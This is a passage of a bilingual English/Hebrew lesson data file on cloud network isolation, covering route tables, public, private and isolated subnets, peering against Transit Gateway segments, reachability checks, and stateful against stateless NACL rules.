<pre>$ aws ec2 describe-route-tables --route-table-ids rtb-0data \\
    --query 'RouteTables[].Routes[].[DestinationCidrBlock,GatewayId,NatGatewayId,State]' --output text
10.20.0.0/16   local    None   active
# that's it: no 0.0.0.0/0. The data subnet can talk inside the VPC and nowhere else.

$ aws ec2 describe-route-tables --route-table-ids rtb-0app ...
10.20.0.0/16   local    None              active
0.0.0.0/0      None     nat-0a1b2c3d4e    active   # out via NAT, never in
pl-63a5400a    vpce-0s3gw          None   active   # S3 through a gateway endpoint (step 5)</pre>
<p>The data subnet has a single line: it can talk inside the VPC and nowhere else. The app subnet also has a way out to the internet through NAT, and a separate path to S3.</p>
<p>Both tables contain the <code>local</code> route, and it can't be removed: <strong>every subnet in a VPC can route to every other subnet in it</strong>. So inside one VPC, L3 separates you from the outside world, not from each other. Separating the tiers inside a VPC is L4's job (step 3). Separating environments takes a separate VPC, and ideally a separate account.</p>
<p>The only other line that matters here is <code>0.0.0.0/0</code>, the default route. Where it points gives the subnet its name.</p>`,
          `<p>Packet מגיע רק אם לכל hop בדרך יש route לכיוון היעד, <em>וגם</em> לתשובה יש route חזרה. בענן, את ה-routes אוכף ה-fabric של הספק, מחוץ ל-VMs שלך. שום דבר שתוקף עושה בתוך instance לא יכול להוסיף מסלול שאין ב-route table. לכן routing הוא כלי הבידוד הכי עמיד שיש לך, וגם זה שהכי פחות משתמשים בו.</p>
<p>הנה שתי route tables מאותו VPC, אחת של ה-subnet של ה-data ואחת של ה-subnet של האפליקציה. השווה כמה שורות יש בכל אחת:</p>
<pre>$ aws ec2 describe-route-tables --route-table-ids rtb-0data \\
    --query 'RouteTables[].Routes[].[DestinationCidrBlock,GatewayId,NatGatewayId,State]' --output text
10.20.0.0/16   local    None   active
# that's it: no 0.0.0.0/0. The data subnet can talk inside the VPC and nowhere else.

$ aws ec2 describe-route-tables --route-table-ids rtb-0app ...
10.20.0.0/16   local    None              active
0.0.0.0/0      None     nat-0a1b2c3d4e    active   # out via NAT, never in
pl-63a5400a    vpce-0s3gw          None   active   # S3 through a gateway endpoint (step 5)</pre>
<p>ל-subnet של ה-data יש שורה אחת: הוא יכול לדבר בתוך ה-VPC, ובשום מקום אחר. ל-subnet של האפליקציה יש גם יציאה לאינטרנט דרך NAT, ומסלול נפרד ל-S3.</p>
<p>בשתי הטבלאות מופיע ה-route של <code>local</code>, ואי אפשר למחוק אותו: <strong>כל subnet ב-VPC יכול לנתב לכל subnet אחר באותו VPC</strong>. כלומר בתוך VPC אחד, L3 מפריד אותך מהעולם שבחוץ, ולא בין החלקים שבפנים. הפרדה בין השכבות בתוך ה-VPC היא העבודה של L4 (שלב 3). הפרדה בין סביבות דורשת VPC נפרד, ועדיף גם account נפרד.</p>
<p>השורה הנוספת שחשובה כאן היא <code>0.0.0.0/0</code>, ה-default route. המקום שאליו היא מצביעה נותן ל-subnet את השם שלו.</p>`
        )
      },
      {
        h: T("Public, private, isolated: one route makes the difference", "ציבורי, פרטי, מבודד: route אחד עושה את ההבדל"),
        body: T(
          `<p>There are three kinds of subnet, and only the second column of this table defines them. The rest follows from it:</p>
<table>
<tr><th>Kind</th><th>Default route</th><th>Reachable from internet?</th><th>Put here</th></tr>
<tr><td>Public</td><td><code>0.0.0.0/0 -&gt; igw-</code></td><td>yes, if the resource has a public IP</td><td>load balancers, NAT gateways, nothing else</td></tr>
<tr><td>Private</td><td><code>0.0.0.0/0 -&gt; nat-</code></td><td>no, outbound only</td><td>app servers, Kubernetes nodes</td></tr>
<tr><td>Isolated</td><td>none</td><td>no, and no outbound either</td><td>databases, caches, internal-only services</td></tr>
</table>
<p>The private kind depends on NAT, and <strong>NAT is one-way by design</strong>. Private hosts start connections out, the NAT gateway rewrites the source to its own Elastic IP, and only replies to those connections come back. Nobody on the internet can open a connection to a host behind it.</p>
<p>That's useful isolation, but NAT is <em>not</em> a firewall. It allows outbound to any destination on any port (step 7 fixes that), and it costs money: in AWS us-east-1 about $0.045 per hour plus $0.045 per GB processed.</p>
<p>Here is how the three kinds look together in one VPC. The routes are in the last column, and the way out disappears in the last row:</p>
<pre>10.20.0.0/16    prod VPC
  10.20.0.0/22     public    a/b/c   ALB, NAT GW          rt: 0/0 -&gt; igw
  10.20.16.0/20    app       a/b/c   EKS nodes + pods      rt: 0/0 -&gt; nat (same AZ)
  10.20.64.0/22    data      a/b/c   RDS, ElastiCache      rt: local only</pre>
<blockquote>⚠️ Production tip: "public" is a property of the route table, so a database launched in the wrong subnet with <code>PubliclyAccessible=true</code> gets an internet-routable address in minutes. Guard it with policy-as-code that forbids data resources in public subnets (step 8). On Azure, VMs used to get outbound internet access without asking. With API versions released after March 31, 2026, new VNets get private subnets by default, but existing VNets don't change. Check the old ones, and use an explicit NAT Gateway or firewall for the way out.</blockquote>
<p>One VPC is now in order. But a company has many, and sooner or later two of them need to talk.</p>`,
          `<p>יש שלושה סוגי subnet, ורק העמודה השנייה בטבלה מגדירה אותם. כל השאר נובע ממנה:</p>
<table>
<tr><th>סוג</th><th>Default route</th><th>נגיש מהאינטרנט?</th><th>מה שמים כאן</th></tr>
<tr><td>Public</td><td><code>0.0.0.0/0 -&gt; igw-</code></td><td>כן, אם למשאב יש IP ציבורי</td><td>load balancers ו-NAT gateways, ושום דבר אחר</td></tr>
<tr><td>Private</td><td><code>0.0.0.0/0 -&gt; nat-</code></td><td>לא, רק יציאה</td><td>שרתי אפליקציה, nodes של Kubernetes</td></tr>
<tr><td>Isolated</td><td>אין</td><td>לא, וגם אין יציאה</td><td>מסדי נתונים, caches, שירותים פנימיים בלבד</td></tr>
</table>
<p>הסוג הפרטי נשען על NAT, ו-<strong>NAT הוא חד-כיווני מעצם התכנון</strong>. מכונות פרטיות פותחות חיבורים החוצה, ה-NAT gateway משכתב את כתובת המקור ל-Elastic IP שלו, ורק תשובות לחיבורים האלה חוזרות. אף אחד באינטרנט לא יכול לפתוח חיבור למכונה שמאחוריו.</p>
<p>זה בידוד שימושי, אבל NAT הוא <em>לא</em> firewall. הוא מאפשר יציאה לכל יעד ולכל port (שלב 7 מתקן את זה), והוא עולה כסף: ב-AWS, באזור us-east-1, בערך $0.045 לשעה ועוד $0.045 לכל GB שעובר.</p>
<p>ככה שלושת הסוגים נראים יחד ב-VPC אחד. ה-routes נמצאים בעמודה האחרונה, והיציאה החוצה נעלמת בשורה האחרונה:</p>
<pre>10.20.0.0/16    prod VPC
  10.20.0.0/22     public    a/b/c   ALB, NAT GW          rt: 0/0 -&gt; igw
  10.20.16.0/20    app       a/b/c   EKS nodes + pods      rt: 0/0 -&gt; nat (same AZ)
  10.20.64.0/22    data      a/b/c   RDS, ElastiCache      rt: local only</pre>
<blockquote>⚠️ טיפ לפרודקשן: "ציבורי" הוא תכונה של ה-route table, ולכן DB שעלה ב-subnet הלא נכון עם <code>PubliclyAccessible=true</code> מקבל כתובת שנגישה מהאינטרנט תוך דקות. שומרים על זה עם policy-as-code שאוסר משאבי data ב-subnets ציבוריים (שלב 8). ב-Azure, מכונות VM היו מקבלות יציאה לאינטרנט בלי לבקש. בגרסאות API שיצאו אחרי 31 במרץ 2026, ל-VNet חדש יש subnets פרטיים כברירת מחדל, אבל VNets קיימים לא משתנים. בדוק את הישנים, והגדר יציאה מפורשת דרך NAT Gateway או firewall.</blockquote>
<p>עכשיו VPC אחד מסודר. אבל לחברה יש הרבה כאלה, ובמוקדם או במאוחר שניים מהם צריכים לדבר.</p>`
        )
      },
      {
        h: T("Connecting VPCs on purpose: peering vs Transit Gateway", "לחבר VPC-ים בכוונה: peering מול Transit Gateway"),
        body: T(
          `<p>It may be a shared-services VPC (CI runners, monitoring), a data platform, or a link to on-prem. How you connect them decides what is isolated from what, and there are two main ways.</p>
<p><strong>VPC peering</strong> is a private link between exactly two VPCs. It is <strong>non-transitive</strong>: if A peers with B and B peers with C, A still can't reach C through B, and for us that's an isolation feature. The CIDRs (address ranges) must not overlap, and you still add routes on both sides, only for the prefixes you want.</p>
<p>A <strong>Transit Gateway</strong> in AWS (TGW for short; Virtual WAN hub in Azure, NCC in GCP) is a regional router that many VPCs attach to. Each attachment is associated with one TGW route table, the one used for traffic it sends, and it propagates its own routes into the tables you choose. So separate tables give you segments. In this example, look for the network that prod and dev both see:</p>
<pre>TGW route table "prod"   : 10.20.0.0/16 (prod-a), 10.21.0.0/16 (prod-b), 10.0.0.0/20 (shared)
TGW route table "dev"    : 10.40.0.0/16 (dev),    10.0.0.0/20 (shared)
TGW route table "shared" : everything (shared must answer both)
# prod attachment associated with "prod", dev with "dev": no route prod &lt;-&gt; dev</pre>
<p>Both see <code>shared</code>, and neither has a line for the other. Prod and dev are connected to the same router and still have no path between them.</p>
<blockquote>💡 Real world: a common audit finding is a TGW with one default route table where every attachment associates and propagates. It's a flat network with extra steps: dev can reach prod RDS if the SGs happen to allow the VPC range. Splitting into segment route tables is usually a one-day change with a big blast-radius win.</blockquote>
<p>All of this works only if addresses are unique, so <strong>plan CIDRs that never overlap</strong> across accounts, regions and on-prem. An address-management tool (IPAM) such as AWS VPC IPAM helps. Overlap is not only an annoyance. It forces NAT hacks between networks, and the "quick fix" is often a big flat route like <code>10.0.0.0/8</code> that silently connects everything.</p>
<p>That kind of route is exactly what nobody notices in a diagram. How do you check that it isn't there?</p>`,
          `<p>זה יכול להיות VPC של שירותים משותפים (CI runners, ניטור), פלטפורמת data, או חיבור ל-on-prem. הדרך שבה מחברים אותם קובעת מה מבודד ממה, ויש שתי דרכים עיקריות.</p>
<p><strong>VPC peering</strong> הוא קישור פרטי בין שני VPC-ים בדיוק. הוא <strong>לא טרנזיטיבי</strong>: אם A מחובר ל-B ו-B מחובר ל-C, עדיין A לא מגיע ל-C דרך B, ומבחינתנו זו יכולת בידוד. טווחי הכתובות (CIDRs) לא יכולים לחפוף, ועדיין מוסיפים routes בשני הצדדים, רק ל-prefixes שאתה רוצה.</p>
<p>ב-AWS יש גם <strong>Transit Gateway</strong> (בקיצור TGW; ב-Azure המקבילה היא Virtual WAN hub, וב-GCP היא NCC). זה router אזורי שהרבה VPC-ים מתחברים אליו. כל attachment משויך ל-route table אחת של ה-TGW, זו שלפיה מנתבים את התעבורה שהוא שולח, ומפיץ את ה-routes שלו לטבלאות שאתה בוחר. לכן טבלאות נפרדות נותנות לך סגמנטים. בדוגמה הזו, חפש את הרשת שגם prod וגם dev רואים:</p>
<pre>TGW route table "prod"   : 10.20.0.0/16 (prod-a), 10.21.0.0/16 (prod-b), 10.0.0.0/20 (shared)
TGW route table "dev"    : 10.40.0.0/16 (dev),    10.0.0.0/20 (shared)
TGW route table "shared" : everything (shared must answer both)
# prod attachment associated with "prod", dev with "dev": no route prod &lt;-&gt; dev</pre>
<p>שניהם רואים את <code>shared</code>, ולאף אחד מהם אין שורה עבור השני. ככה prod ו-dev מחוברים לאותו router, ועדיין אין ביניהם מסלול.</p>
<blockquote>💡 מהשטח: ממצא audit נפוץ הוא TGW עם route table ברירת מחדל אחת, שכל attachment משויך אליה ומפיץ אליה. זו רשת שטוחה עם צעדים נוספים: dev מגיע ל-RDS של prod אם ה-SGs במקרה מרשים את טווח ה-VPC. פיצול לטבלאות לפי סגמנט הוא בדרך כלל שינוי של יום אחד עם רווח גדול ב-blast radius.</blockquote>
<p>כל זה עובד רק אם הכתובות ייחודיות, אז <strong>תתכנן CIDRs שאף פעם לא חופפים</strong> בין accounts, בין regions ומול on-prem. כלי לניהול כתובות (IPAM), למשל AWS VPC IPAM, עוזר כאן. חפיפה היא לא רק מטרד. היא מכריחה פתרונות NAT מאולתרים בין רשתות, ו"התיקון המהיר" הוא הרבה פעמים route שטוח וגדול כמו <code>10.0.0.0/8</code>, שמחבר בשקט את הכול.</p>
<p>Route כזה הוא בדיוק מה שאף אחד לא רואה בדיאגרמה. איך בודקים שהוא לא שם?</p>`
        )
      },
      {
        h: T("Prove it: routes that must not exist", "להוכיח שזה עובד: routes שאסור שיהיו"),
        body: T(
          `<p>In two ways. <strong>Config checks</strong> read the route tables, and <strong>live probes</strong> try to send a packet. You want both, because a table can be right while the traffic takes a path you forgot. The first check below is config, the other three are live. The comments say which must fail:</p>
<pre># 1. Config: no isolated (data) subnet may have a default route
$ aws ec2 describe-route-tables \\
    --filters Name=association.subnet-id,Values=subnet-0data1a \\
    --query "RouteTables[].Routes[?DestinationCidrBlock=='0.0.0.0/0']"
[ [] ]                                   # MUST be empty

# 2. Live, from a host in the data subnet: no way out
$ curl -sS -m 5 https://ifconfig.me
curl: (28) Connection timed out after 5001 milliseconds    # MUST FAIL

# 3. Live, from a host in the app subnet: out via NAT, with the NAT's IP
$ curl -sS -m 5 https://checkip.amazonaws.com
3.120.44.18                              # MUST SUCCEED and equal the NAT EIP

# 4. Live, from a dev VPC host: prod CIDR is unreachable
$ traceroute -n -T -p 5432 -w 2 10.20.64.10
 1  * * *
 2  * * *                                # MUST FAIL: no route, packets die at hop 1</pre>
<p>Checks 1 and 2 say the same thing from two sides: the data subnet has no default route, and in practice it can't get out. Check 3 is the positive control. If it fails too, your test may simply be broken. Check 4 is the auditor's question, and here the packets die at the first hop.</p>
<p>A probe only tests the one path you tried. To cover the config itself, ask the cloud's analyzer to prove the negative with math. For example, run AWS Reachability Analyzer from a dev ENI to the prod RDS ENI: the answer should be <code>NetworkPathFound: false</code> with an explanation like "no route to destination in the TGW route table". Step 8 shows the full commands.</p>
<p>So in the opening story the word "private" on the diagram proved nothing. A route table without a line for dev would have. Remember: a route to an Internet Gateway makes a subnet public, a route to NAT makes it private, no default route makes it isolated, and peering doesn't chain.</p>
<p>One gap is still open. Inside the VPC the <code>local</code> route connects everything, so the web tier has a road to the database. Closing single ports on that road is <a href="#/lesson/iso-3-l4-firewalls">step 3, L4 firewalls</a>. If the CIDR arithmetic felt fast, go back to <a href="#/lesson/net-ip-cidr">IP addresses and CIDR</a>.</p>`,
          `<p>בשתי דרכים. <strong>בדיקות קונפיגורציה</strong> קוראות את ה-route tables, ו<strong>בדיקות חיות</strong> מנסות לשלוח packet. צריך את שתיהן, כי טבלה יכולה להיות נכונה בזמן שהתעבורה עוברת במסלול ששכחת. הבדיקה הראשונה כאן היא של הקונפיגורציה, ושלוש האחרות חיות. ההערות אומרות מה חייב להיכשל:</p>
<pre># 1. Config: no isolated (data) subnet may have a default route
$ aws ec2 describe-route-tables \\
    --filters Name=association.subnet-id,Values=subnet-0data1a \\
    --query "RouteTables[].Routes[?DestinationCidrBlock=='0.0.0.0/0']"
[ [] ]                                   # MUST be empty

# 2. Live, from a host in the data subnet: no way out
$ curl -sS -m 5 https://ifconfig.me
curl: (28) Connection timed out after 5001 milliseconds    # MUST FAIL

# 3. Live, from a host in the app subnet: out via NAT, with the NAT's IP
$ curl -sS -m 5 https://checkip.amazonaws.com
3.120.44.18                              # MUST SUCCEED and equal the NAT EIP

# 4. Live, from a dev VPC host: prod CIDR is unreachable
$ traceroute -n -T -p 5432 -w 2 10.20.64.10
 1  * * *
 2  * * *                                # MUST FAIL: no route, packets die at hop 1</pre>
<p>בדיקות 1 ו-2 אומרות את אותו דבר משני צדדים: ל-subnet של ה-data אין default route, ובפועל הוא לא מצליח לצאת. בדיקה 3 היא זו שחייבת להצליח. אם גם היא נכשלת, יכול להיות שהבדיקה עצמה שבורה. בדיקה 4 היא השאלה של המבקר, וכאן ה-packets מתים כבר ב-hop הראשון.</p>
<p>בדיקה חיה מכסה רק את המסלול האחד שניסית. כדי לכסות את הקונפיגורציה עצמה, מבקשים מה-analyzer של הענן להוכיח את השלילה במתמטיקה. למשל, מריצים את AWS Reachability Analyzer מ-ENI של dev ל-ENI של ה-RDS ב-prod: התשובה צריכה להיות <code>NetworkPathFound: false</code>, עם הסבר שאומר שאין route ליעד ב-route table של ה-TGW. שלב 8 מראה את הפקודות המלאות.</p>
<p>אז בסיפור שבפתיחה, המילה "פרטי" על הדיאגרמה לא הוכיחה כלום. Route table בלי שורה עבור dev הייתה מוכיחה. מה לזכור: route ל-Internet Gateway הופך subnet לציבורי, route ל-NAT הופך אותו לפרטי, בלי default route הוא מבודד, ו-peering לא משתרשר.</p>
<p>נשאר חור אחד פתוח. בתוך ה-VPC, ה-route של <code>local</code> מחבר את הכול, ולכן לשכבת ה-web יש כביש עד ה-DB. סגירה של ports בודדים על הכביש הזה היא <a href="#/lesson/iso-3-l4-firewalls">שלב 3, firewalls ב-L4</a>. אם החשבון של ה-CIDR רץ לך מהר מדי, חזור ל<a href="#/lesson/net-ip-cidr">שיעור על כתובות IP ו-CIDR</a>.</p>`
        )
      }
    ],
    diagram: `                 internet
                    |
               [ IGW ]
                    |
   public  10.20.0.0/22   [ALB] [NAT GW]      rt: 0/0 -> igw
                    |        ^
   app     10.20.16.0/20  [nodes/pods] ------+   rt: 0/0 -> nat
                    |
   data    10.20.64.0/22  [RDS] [Redis]          rt: local only (no 0/0)

   TGW:  rt-prod {prod-a, prod-b, shared}   rt-dev {dev, shared}   => prod X dev`,
    handsOn: [
      { cmd: "aws ec2 describe-route-tables --query 'RouteTables[].{rt:RouteTableId,subnets:Associations[].SubnetId,routes:Routes[].DestinationCidrBlock}'", what: T("Dump every route table with its subnets and destinations. Look for 0.0.0.0/0 on subnets that hold data.", "להציג כל route table עם ה-subnets והיעדים שלה. מחפשים 0.0.0.0/0 על subnets שמחזיקים data.") },
      { cmd: "aws ec2 get-transit-gateway-route-table-associations --transit-gateway-route-table-id tgw-rtb-0prod", what: T("See which VPC attachments use the prod TGW route table. A dev attachment here is a hole between environments.", "לראות אילו attachments של VPC משתמשים ב-route table של prod ב-TGW. Attachment של dev כאן הוא חור בין סביבות.") },
      { cmd: "ip route get 10.20.64.10", what: T("On a Linux host, ask the kernel which route and interface it would use for a destination, before blaming the firewall.", "על מכונת Linux, לשאול את ה-kernel באיזה route וממשק הוא היה משתמש ליעד, לפני שמאשימים את ה-firewall.") },
      { cmd: "curl -sS -m 5 https://checkip.amazonaws.com", what: T("From a private subnet: prints the NAT gateway's public IP (allowed). From an isolated subnet: must time out.", "מ-subnet פרטי: מדפיס את ה-IP הציבורי של ה-NAT gateway (מותר). מ-subnet מבודד: חייב להיגמר ב-timeout.") }
    ],
    mnemonic: T(
      "\"No road, no guard needed.\" Public = route to IGW, private = route to NAT, isolated = no route. Peering doesn't chain; TGW route tables are your segments.",
      "\"אין כביש, אין צורך בשומר.\" Public = route ל-IGW, private = route ל-NAT, isolated = אין route. Peering לא משתרשר; ה-route tables של ה-TGW הם הסגמנטים שלך."
    ),
    pitfalls: [
      T("Believing subnets inside one VPC are isolated from each other. The local route connects them all; you need security groups between tiers.", "להאמין ש-subnets באותו VPC מבודדים זה מזה. ה-route של local מחבר את כולם; צריך security groups בין השכבות."),
      T("Giving the data subnet a NAT route 'for patches'. Use VPC endpoints or a patch repository mirror instead, and keep the data tier with no way out.", "לתת ל-subnet של ה-data route ל-NAT 'בשביל עדכונים'. תשתמש ב-VPC endpoints או ב-mirror של repository, ותשאיר לשכבת ה-data בלי שום יציאה."),
      T("One TGW route table for everything: every VPC can route to every other, and SGs that allow the VPC range become a prod/dev bridge.", "Route table אחת ב-TGW לכל דבר: כל VPC יכול לנתב לכל VPC אחר, ו-SGs שמרשים את טווח ה-VPC הופכים לגשר בין prod ל-dev."),
      T("Overlapping CIDRs between environments, 'fixed' later with a broad 10.0.0.0/8 route that connects everything.", "CIDRs חופפים בין סביבות, ש'מתוקנים' אחר כך עם route רחב של 10.0.0.0/8 שמחבר את הכול.")
    ],
    interview: [
      {
        q: T("What makes a subnet public in AWS, and how do you guarantee a database can never be reached from the internet?", "מה הופך subnet לציבורי ב-AWS, ואיך מבטיחים ש-DB לא יהיה נגיש מהאינטרנט אף פעם?"),
        a: T("A subnet is public when its route table sends 0.0.0.0/0 to an Internet Gateway. For the DB: put it in an isolated subnet group with no default route, PubliclyAccessible=false, an SG that only allows the app SG on 5432, and a policy-as-code check plus a Reachability Analyzer test in CI that fail if any of these drift.", "Subnet ציבורי כשה-route table שלו שולח 0.0.0.0/0 ל-Internet Gateway. ל-DB: לשים אותו ב-subnet group מבודד בלי default route, עם PubliclyAccessible=false ו-SG שמרשה רק את ה-SG של האפליקציה על 5432, ולהוסיף בדיקת policy-as-code ובדיקת Reachability Analyzer ב-CI שנכשלות אם משהו מאלה זז.")
      },
      {
        q: T("Peering or Transit Gateway for 40 VPCs across prod and dev?", "Peering או Transit Gateway עבור 40 VPC-ים ב-prod וב-dev?"),
        a: T("Transit Gateway. Full-mesh peering needs n(n-1)/2 = 780 connections and route updates everywhere. With a TGW you attach each VPC once and use separate route tables per segment (prod, dev, shared) so isolation is explicit. Keep peering for a few high-bandwidth pairs where TGW data processing cost matters.", "Transit Gateway. Full mesh של peering צריך n(n-1)/2 = 780 חיבורים ועדכוני routes בכל מקום. עם TGW מחברים כל VPC פעם אחת ומשתמשים ב-route tables נפרדות לכל סגמנט (prod, dev, shared), כך שהבידוד מפורש. Peering שומרים לכמה זוגות עם הרבה bandwidth, שבהם עלות עיבוד ה-data של ה-TGW משמעותית.")
      }
    ],
    quiz: [
      {
        q: T("A VPC has subnets app and data with no NACLs and an SG that allows the whole VPC CIDR. Can app reach data?", "ב-VPC יש subnets בשם app ו-data, בלי NACLs, ו-SG שמרשה את כל ה-CIDR של ה-VPC. האם app מגיע ל-data?"),
        options: [T("No, different subnets are isolated", "לא, subnets שונים מבודדים"), T("Yes: the local route connects all subnets, and the SG allows it", "כן: ה-route של local מחבר את כל ה-subnets, וה-SG מרשה"), T("Only through the NAT gateway", "רק דרך ה-NAT gateway"), T("Only if peering is configured", "רק אם מוגדר peering")],
        answer: 1,
        explain: T("The local route can't be removed. Isolation between tiers inside a VPC comes from SGs (and optionally NACLs), not from routing.", "אי אפשר למחוק את ה-route של local. בידוד בין שכבות בתוך VPC מגיע מ-SGs (ואופציונלית NACLs), לא מ-routing.")
      },
      {
        q: T("VPC A peers with B, B peers with C. Can a host in A reach C?", "VPC A מחובר ב-peering ל-B, ו-B מחובר ל-C. האם מכונה ב-A מגיעה ל-C?"),
        options: [T("Yes, through B", "כן, דרך B"), T("No: VPC peering is non-transitive", "לא: VPC peering לא טרנזיטיבי"), T("Yes, if B has a NAT gateway", "כן, אם ל-B יש NAT gateway"), T("Only for ICMP", "רק ל-ICMP")],
        answer: 1,
        explain: T("Peering doesn't do transit routing. To connect A and C you need a direct peering or a Transit Gateway with routes that allow it.", "Peering לא עושה transit routing. כדי לחבר את A ו-C צריך peering ישיר או Transit Gateway עם routes שמאפשרים את זה.")
      },
      {
        q: T("From a host in the data subnet, `curl https://ifconfig.me` returns an IP address. What's wrong?", "ממכונה ב-subnet של ה-data, הפקודה `curl https://ifconfig.me` מחזירה כתובת IP. מה לא בסדר?"),
        options: [T("Nothing, that's normal", "כלום, זה תקין"), T("The data subnet has a default route (NAT or IGW) it shouldn't have", "ל-subnet של ה-data יש default route (ל-NAT או ל-IGW) שלא אמור להיות לו"), T("DNS is misconfigured", "ה-DNS מוגדר לא נכון"), T("The SG is stateless", "ה-SG הוא stateless")],
        answer: 1,
        explain: T("An isolated subnet must have no route to 0.0.0.0/0, so the request should time out.", "ל-subnet מבודד אסור שיהיה route ל-0.0.0.0/0, אז הבקשה הייתה צריכה להיגמר ב-timeout.")
      }
    ],
    playground: "cidr",
    related: ["net-vpc", "net-ip-cidr", "net-nat-conntrack", "iso-1-l2", "iso-3-l4-firewalls"]
  });

  // ------------------------------------------------------------------ iso-3: L4
  INFRA.lessons.push({
    id: "iso-3-l4-firewalls",
    track: "networking",
    order: 143,
    icon: "🚧",
    level: 2,
    minutes: 15,
    title: T("Isolation step 3: L4 firewalls (SGs, NACLs, NSGs, nftables)", "בידוד שלב 3: firewalls ב-L4 (SGs, NACLs, NSGs, nftables)"),
    tldr: T(
      "L4 rules decide on IP, protocol and port. Security groups and NSGs are stateful (replies flow back automatically) and should reference each other instead of CIDRs; NACLs are stateless and need ephemeral ports open for replies; host firewalls (nftables) are the last wall on the machine itself. Always default deny, always test from the wrong side.",
      "חוקי L4 מחליטים לפי IP, פרוטוקול ו-port. Security groups ו-NSGs הם stateful (תשובות חוזרות אוטומטית) וצריכים להפנות אחד לשני במקום ל-CIDRs; NACLs הם stateless וצריכים ephemeral ports פתוחים בשביל התשובות; ו-firewall על המכונה (nftables) הוא הקיר האחרון על המכונה עצמה. תמיד default deny, ותמיד לבדוק מהצד הלא נכון."
    ),
    intro: T(
      `<p>You add a rule to the network ACL of the database subnet: allow TCP 5432 from the app subnet. It's the right port and the right source, and every client now times out. You check the rule three times. It's correct. The request does reach the database, and the answer dies on the way back.</p>
<p>That small mystery is a good way into L4 firewalls, which decide by IP, protocol and port. You'll see why some of them need a rule for the answer and some don't, how to write rules that survive autoscaling, and how to add one more wall on the machine itself. At the end you'll run the same probe from a right place and a wrong place and know what each result means.</p>`,
      `<p>אתה מוסיף חוק ל-network ACL של ה-subnet של ה-DB: לאפשר TCP 5432 מה-subnet של האפליקציה. ה-port נכון, המקור נכון, ועכשיו כל client מקבל timeout. אתה בודק את החוק שלוש פעמים. הוא תקין. הבקשה כן מגיעה ל-DB, והתשובה מתה בדרך חזרה.</p>
<p>התעלומה הקטנה הזו היא כניסה טובה ל-firewalls ב-L4, שמחליטים לפי IP, פרוטוקול ו-port. תראה למה חלק מהם צריכים חוק גם לתשובה וחלק לא, איך כותבים חוקים ששורדים autoscaling, ואיך מוסיפים עוד קיר על המכונה עצמה. בסוף תריץ את אותה בדיקה ממקום נכון וממקום לא נכון, ותדע מה כל תוצאה אומרת.</p>`
    ),
    analogy: T(
      "A stateful firewall is a doorman with a memory: he lets you out, remembers your face, and lets you back in without asking. A stateless firewall is a turnstile that reads every ticket in both directions: if you didn't buy a return ticket (ephemeral ports), you're stuck outside. Referencing a security group instead of an IP is like a guest list by job title ('anyone from Accounting') instead of by name.",
      "Firewall שהוא stateful הוא שוער עם זיכרון: הוא נותן לך לצאת, זוכר את הפנים שלך, ומכניס אותך בחזרה בלי לשאול. Firewall שהוא stateless הוא קרוסלת כניסה שבודקת כל כרטיס בשני הכיוונים: אם לא קנית כרטיס חזור (ephemeral ports), אתה נשאר בחוץ. הפניה ל-security group במקום ל-IP היא כמו רשימת אורחים לפי תפקיד ('כל מי שמהנהלת חשבונות') במקום לפי שם."
    ),
    sections: [
      {
        h: T("Stateful vs stateless: who remembers the connection?", "Stateful מול stateless: מי זוכר את החיבור?"),
        body: T(
          `<p>A TCP connection has two directions. The client connects to port 5432, but it sends from a random port of its own, the <strong>ephemeral source port</strong>, and the server replies to that one. The default range on Linux is <code>32768-60999</code> and on Windows <code>49152-65535</code>. AWS recommends allowing <code>1024-65535</code> to cover all clients.</p>
<p>A <strong>stateful</strong> firewall tracks the connection (in Linux this is called conntrack). Allow inbound 5432 and the reply is allowed automatically, so you only write rules for who <em>starts</em> the connection. AWS security groups, Azure NSGs, GCP firewall rules and nftables with <code>ct state</code> all work this way.</p>
<p>A <strong>stateless</strong> firewall judges every packet alone. AWS NACLs and many hardware ACLs are like that. Allowing inbound 5432 to the DB subnet is not enough: you must also allow outbound to <code>1024-65535</code> back to the app subnet, or the replies are dropped. Here is a NACL that works. The line that was missing in our story is under Outbound:</p>
<pre>NACL for the data subnet (evaluated lowest number first, first match wins)
Inbound
 100  ALLOW  tcp  5432         from 10.20.16.0/20   (app tier)
 *    DENY   all  all          from 0.0.0.0/0
Outbound
 100  ALLOW  tcp  1024-65535   to   10.20.16.0/20   (replies to app)
 *    DENY   all  all          to   0.0.0.0/0</pre>
<p>The outbound rule looks strange, because it opens a huge port range. It's the price of having no memory: the NACL can't tell a reply from a new connection.</p>
<p>So use stateful groups as your <strong>real policy</strong> and NACLs only as a coarse, rarely-changed guardrail (for example "the data subnet never talks to the public subnet"). Fine-grained policy in NACLs ends as a numbered list nobody dares touch. And the stateful groups have one more advantage, which NACLs can't offer at all.</p>`,
          `<p>לחיבור TCP יש שני כיוונים. ה-client מתחבר ל-port 5432, אבל הוא שולח מ-port אקראי משלו, ה-<strong>ephemeral source port</strong>, והשרת עונה אליו. הטווח שמוגדר כברירת מחדל ב-Linux הוא <code>32768-60999</code>, וב-Windows הוא <code>49152-65535</code>. ההמלצה של AWS היא לאפשר <code>1024-65535</code> כדי לכסות כל client.</p>
<p>Firewall שהוא <strong>stateful</strong> עוקב אחרי החיבור (ב-Linux קוראים לזה conntrack). מאפשרים inbound ל-5432 והתשובה מותרת אוטומטית, אז כותבים חוקים רק לגבי מי <em>פותח</em> את החיבור. ככה עובדים security groups ב-AWS, וגם NSGs ב-Azure, חוקי firewall ב-GCP, ו-nftables עם <code>ct state</code>.</p>
<p>Firewall שהוא <strong>stateless</strong> שופט כל packet לבד. כאלה הם NACLs ב-AWS והרבה ACLs בחומרה. לאפשר inbound ל-5432 ל-subnet של ה-DB לא מספיק: צריך לאפשר גם outbound ל-<code>1024-65535</code> חזרה ל-subnet של האפליקציה, אחרת התשובות נזרקות. הנה NACL שעובד. השורה שהייתה חסרה בסיפור שלנו נמצאת תחת Outbound:</p>
<pre>NACL for the data subnet (evaluated lowest number first, first match wins)
Inbound
 100  ALLOW  tcp  5432         from 10.20.16.0/20   (app tier)
 *    DENY   all  all          from 0.0.0.0/0
Outbound
 100  ALLOW  tcp  1024-65535   to   10.20.16.0/20   (replies to app)
 *    DENY   all  all          to   0.0.0.0/0</pre>
<p>חוק ה-outbound נראה מוזר, כי הוא פותח טווח ports ענק. זה המחיר של firewall בלי זיכרון: ה-NACL לא יודע להבדיל בין תשובה לבין חיבור חדש.</p>
